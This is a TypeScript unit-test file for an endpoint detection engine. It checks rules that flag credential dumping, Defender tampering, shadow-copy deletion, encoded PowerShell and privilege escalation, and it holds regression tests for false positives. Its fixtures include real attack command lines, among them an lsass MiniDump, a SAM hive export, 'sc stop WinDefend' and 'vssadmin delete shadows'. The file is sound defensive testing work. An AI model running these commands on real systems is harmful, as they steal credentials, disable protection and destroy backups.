import { DetectionEngine } from './detection.engine';
import { DetectionContext, ProcessFact } from './techniques';

const engine = new DetectionEngine();

function ctx(overrides: Partial<DetectionContext> = {}): DetectionContext {
  return {
    deviceId: 'DEV-TEST', platform: 'windows',
    processes: [], connections: [], sessions: [], services: [],
    observedAt: new Date('2026-05-12T10:00:00Z'),
    ...overrides,
  };
}

const proc = (o: Partial<ProcessFact>): ProcessFact => ({
  pid: 100, ppid: 50, name: 'x.exe', ...o,
});

describe('R-EDR-001 office spawns interpreter', () => {
  it('detects Word spawning PowerShell', () => {
    const hits = engine.evaluate(ctx({
      processes: [proc({ name: 'powershell.exe', parentName: 'WINWORD.EXE', cmdline: 'powershell.exe -w hidden' })],
    }));
    const hit = hits.find((h) => h.ruleId === 'R-EDR-001');
    expect(hit).toBeDefined();
    expect(hit.mitreTechnique).toBe('T1059');
    expect(hit.actionable).toBe(true);
    expect(hit.processChain).toEqual(['WINWORD.EXE', 'powershell.exe']);
  });

  it('does not fire when explorer spawns PowerShell', () => {
    const hits = engine.evaluate(ctx({
      processes: [proc({ name: 'powershell.exe', parentName: 'explorer.exe' })],
    }));
    expect(hits.find((h) => h.ruleId === 'R-EDR-001')).toBeUndefined();
  });
});

describe('R-EDR-002 encoded command', () => {
  it('detects -EncodedCommand at high confidence', () => {
    const hits = engine.evaluate(ctx({
      processes: [proc({ name: 'powershell.exe', cmdline: 'powershell.exe -EncodedCommand JABzAD0A' })],
    }));
    const hit = hits.find((h) => h.ruleId === 'R-EDR-002');
    expect(hit.confidence).toBe(0.9);
  });

  it('detects inline base64 without a flag at lower confidence', () => {
    const blob = 'A'.repeat(100);
    const hits = engine.evaluate(ctx({
      processes: [proc({ name: 'pwsh', cmdline: `pwsh ${blob}` })],
    }));
    expect(hits.find((h) => h.ruleId === 'R-EDR-002').confidence).toBe(0.7);
  });

  it('ignores an ordinary interpreter invocation', () => {
    const hits = engine.evaluate(ctx({
      processes: [proc({ name: 'bash', cmdline: 'bash /usr/local/bin/deploy.sh' })],
    }));
    expect(hits.find((h) => h.ruleId === 'R-EDR-002')).toBeUndefined();
  });
});

describe('R-EDR-004 credential access', () => {
  it('detects a reference to lsass', () => {
    const hits = engine.evaluate(ctx({
      processes: [proc({ name: 'rundll32.exe', cmdline: 'rundll32 comsvcs.dll MiniDump lsass.exe out.dmp' })],
    }));
    expect(hits.find((h) => h.ruleId === 'R-EDR-004').severity).toBe('critical');
  });

  it('does not flag the credential store process referencing itself', () => {
    const hits = engine.evaluate(ctx({
      processes: [proc({ name: 'lsass.exe', cmdline: 'C:\\Windows\\System32\\lsass.exe' })],
    }));
    expect(hits.find((h) => h.ruleId === 'R-EDR-004')).toBeUndefined();
  });
});

describe('R-EDR-005 security tool tampering', () => {
  it('detects stopping Defender', () => {
    const hits = engine.evaluate(ctx({
      processes: [proc({ name: 'cmd.exe', cmdline: 'sc stop WinDefend msmpeng' })],
    }));
    expect(hits.find((h) => h.ruleId === 'R-EDR-005').severity).toBe('critical');
  });

  it('does not fire on stopping an unrelated service', () => {
    const hits = engine.evaluate(ctx({
      processes: [proc({ name: 'cmd.exe', cmdline: 'sc stop Spooler' })],
    }));
    expect(hits.find((h) => h.ruleId === 'R-EDR-005')).toBeUndefined();
  });
});

describe('R-EDR-009 ransomware behaviour', () => {
  it('detects shadow copy deletion at near-certain match confidence', () => {
    const hits = engine.evaluate(ctx({
      processes: [proc({ name: 'cmd.exe', cmdline: 'vssadmin delete shadows /all /quiet' })],
    }));
    const hit = hits.find((h) => h.ruleId === 'R-EDR-009');
    expect(hit.confidence).toBe(0.95);
    expect(hit.mitreTactic).toBe('Impact');
  });
});

describe('R-EDR-007 privilege escalation', () => {
  it('is actionable when driven by a shell, not when interactive', () => {
    const fromShell = engine.evaluate(ctx({
      processes: [proc({ name: 'sudo', parentName: 'bash', cmdline: 'sudo /bin/sh' })],
    })).find((h) => h.ruleId === 'R-EDR-007');
    expect(fromShell.actionable).toBe(true);

    const interactive = engine.evaluate(ctx({
      processes: [proc({ name: 'sudo', parentName: 'Terminal', cmdline: 'sudo apt update' })],
    })).find((h) => h.ruleId === 'R-EDR-007');
    expect(interactive.actionable).toBe(false);
  });
});

describe('shadow rules', () => {
  it('marks orphaned interpreters non-actionable', () => {
    const hits = engine.evaluate(ctx({
      processes: [proc({ name: 'bash', parentKnown: false })],
    }));
    const hit = hits.find((h) => h.ruleId === 'R-EDR-011');
    expect(hit).toBeDefined();
    expect(hit.actionable).toBe(false);
  });
});

describe('determinism and deduplication', () => {
  it('produces identical output for identical input', () => {
    const input = ctx({
      processes: [proc({ name: 'powershell.exe', parentName: 'WINWORD.EXE', cmdline: 'powershell -enc AAA' })],
    });
    expect(JSON.stringify(engine.evaluate(input))).toEqual(JSON.stringify(engine.evaluate(input)));
  });

  it('collapses the same finding observed twice in one sweep', () => {
    const p = proc({ name: 'powershell.exe', parentName: 'WINWORD.EXE', cmdline: 'powershell -w hidden' });
    const hits = engine.evaluate(ctx({ processes: [p, { ...p }] }));
    expect(hits.filter((h) => h.ruleId === 'R-EDR-001')).toHaveLength(1);
  });

  it('produces a stable detection key across sweeps', () => {
    const input = ctx({ processes: [proc({ name: 'powershell.exe', parentName: 'WINWORD.EXE' })] });
    const a = engine.evaluate(input)[0];
    const b = engine.evaluate(input)[0];
    expect(engine.detectionKey('DEV-1', a)).toEqual(engine.detectionKey('DEV-1', b));
  });

  it('gives different devices different detection keys', () => {
    const hit = engine.evaluate(ctx({
      processes: [proc({ name: 'powershell.exe', parentName: 'WINWORD.EXE' })],
    }))[0];
    expect(engine.detectionKey('DEV-1', hit)).not.toEqual(engine.detectionKey('DEV-2', hit));
  });

  it('survives a rule that throws', () => {
    // A malformed process must not take down the sweep.
    const hits = engine.evaluate(ctx({ processes: [{ pid: 1 } as any] }));
    expect(Array.isArray(hits)).toBe(true);
  });
});

// ── Regression: false positives observed against a live macOS machine ───────
// Every case below was raised by the engine on a real developer laptop before
// the matchers were tightened. They are the reason short tokens are never
// substring-matched.
describe('real-world false positives (regression)', () => {
  it("does not treat 'MacintoshExtension' as a shell because it contains 'sh'", () => {
    const hits = engine.evaluate(ctx({
      platform: 'darwin',
      processes: [proc({
        name: 'WallpaperMacintoshExtension',
        path: '/System/Library/ExtensionKit/Extensions/WallpaperMacintoshExtension.appex/Contents/MacOS/WallpaperMacintoshExtension',
        cmdline: '/System/.../WallpaperMacintoshExtension -LaunchArguments eyJzZXJ2aWNlTmFtZSI6ImNvbS5hcHBsZS53YWxscGFwZXIiLCJ2ZXJzaW9uIjoxfQAAAAAAAAAAAAAAAAAAAAAAAAAA',
      })],
    }));
    expect(hits.find((h) => h.ruleId === 'R-EDR-002')).toBeUndefined();
  });

  it("does not treat 'ShortcutsWidgetExtension' as a shell", () => {
    const hits = engine.evaluate(ctx({
      platform: 'darwin',
      processes: [proc({
        name: 'ShortcutsWidgetExtension',
        cmdline: '/System/Applications/Shortcuts.app/... -LaunchArguments eyJlbmhhbmNlZCI6dHJ1ZSwidmVyc2lvbiI6MSwiZXh0cmEiOiJwYWRkaW5nIn0AAAAAAAAAAAAAAAAA',
      })],
    }));
    expect(hits.find((h) => h.ruleId === 'R-EDR-002')).toBeUndefined();
  });

  it("does not treat 'runAsRoot' as the 'runas' escalation marker", () => {
    const hits = engine.evaluate(ctx({
      platform: 'darwin',
      processes: [proc({ name: 'lsd', path: '/usr/libexec/lsd', cmdline: '/usr/libexec/lsd runAsRoot' })],
    }));
    expect(hits.find((h) => h.ruleId === 'R-EDR-007')).toBeUndefined();
  });

  it("does not treat 'sample' as the SAM credential store", () => {
    const hits = engine.evaluate(ctx({
      processes: [proc({ name: 'node', cmdline: 'node build.js --fixture sample-data.json' })],
    }));
    expect(hits.find((h) => h.ruleId === 'R-EDR-004')).toBeUndefined();
  });

  it('still detects a genuine sh invocation', () => {
    const hits = engine.evaluate(ctx({
      platform: 'darwin',
      processes: [proc({ name: 'sh', path: '/bin/sh', parentName: 'Microsoft Word', cmdline: 'sh -c curl evil' })],
    }));
    expect(hits.find((h) => h.ruleId === 'R-EDR-001')).toBeDefined();
  });

  it('still detects a genuine runas escalation', () => {
    const hits = engine.evaluate(ctx({
      processes: [proc({ name: 'cmd.exe', parentName: 'powershell.exe', cmdline: 'runas /user:Administrator cmd.exe' })],
    }));
    expect(hits.find((h) => h.ruleId === 'R-EDR-007')).toBeDefined();
  });

  it('still detects a genuine SAM hive access', () => {
    const hits = engine.evaluate(ctx({
      processes: [proc({ name: 'reg.exe', cmdline: 'reg save HKLM\\SAM C:\\temp\\sam' })],
    }));
    expect(hits.find((h) => h.ruleId === 'R-EDR-004')).toBeDefined();
  });
});

describe('behavioural score', () => {
  it('is zero with no actionable detections', () => {
    expect(engine.behavioralScore([]).score).toBe(0);
  });

  it('does NOT sum severities — many mediums stay below one critical', () => {
    const medium = { severity: 'medium', confidence: 1, actionable: true, ruleId: 'r', name: 'n' } as any;
    const critical = { severity: 'critical', confidence: 1, actionable: true, ruleId: 'r', name: 'n' } as any;
    const manyMediums = engine.behavioralScore(Array(20).fill(medium)).score;
    const oneCritical = engine.behavioralScore([critical]).score;
    expect(manyMediums).toBeLessThan(oneCritical);
  });

  it('ignores shadow detections entirely', () => {
    const shadow = { severity: 'critical', confidence: 1, actionable: false, ruleId: 'r', name: 'n' } as any;
    expect(engine.behavioralScore([shadow]).score).toBe(0);
  });

  it('scales by match confidence', () => {
    const high = { severity: 'high', confidence: 1.0, actionable: true, ruleId: 'r', name: 'n' } as any;
    const low = { severity: 'high', confidence: 0.4, actionable: true, ruleId: 'r', name: 'n' } as any;
    expect(engine.behavioralScore([high]).score).toBeGreaterThan(engine.behavioralScore([low]).score);
  });
});
